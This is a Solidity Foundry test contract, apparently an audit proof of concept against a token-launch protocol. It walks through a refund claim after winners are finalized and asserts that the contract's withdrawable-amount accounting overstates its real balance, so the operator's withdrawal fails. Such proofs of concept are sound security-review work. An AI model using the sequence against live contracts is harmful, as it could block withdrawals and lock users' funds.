// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_455_L01_r3 is ExhibitHarness {
    bytes32 internal constant WINNER_ID = bytes32(uint256(0x1001));
    bytes32 internal constant REFUND_ID = bytes32(uint256(0x1002));

    function exploit() internal override {
        _impact("token_decimals", 18);
        _protocol(address(launch));
        _measureToken(address(currency));

        _setupLaunchGroup();
        _createTwoParticipations();
        _finalizeAndComplete();

        uint256 withdrawableBefore = launch.getWithdrawableAmountByCurrency(address(currency));

        _attacker(user2);
        _claimRefund();

        uint256 withdrawableAfter = launch.getWithdrawableAmountByCurrency(address(currency));
        uint256 balanceAfter = currency.balanceOf(address(launch));

        vm.prank(testWithdrawalAddress);
        (bool ok,) = address(launch).call(
            abi.encodeWithSelector(Launch.withdraw.selector, address(currency), withdrawableBefore)
        );

        assertFalse(ok, "withdraw succeeded despite stale accounting");
        assertGt(withdrawableAfter, balanceAfter, "no overstatement");
    }

    function _createTwoParticipations() private {
        bytes32[] memory ids = new bytes32[](2);
        ids[0] = WINNER_ID;
        ids[1] = REFUND_ID;

        address[] memory users = new address[](2);
        users[0] = user1;
        users[1] = user2;

        _setupParticipations(ids, users);
    }

    function _finalizeAndComplete() private {
        bytes32[] memory winners = new bytes32[](1);
        winners[0] = WINNER_ID;

        vm.prank(operator);
        launch.finalizeWinners(testLaunchGroupId, winners);

        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);
    }

    function _claimRefund() private {
        ClaimRefundRequest memory req = ClaimRefundRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: REFUND_ID,
            userId: bytes32(uint256(2)),
            userAddress: user2,
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));

        vm.prank(user2);
        launch.claimRefund(req, sig);
    }
}
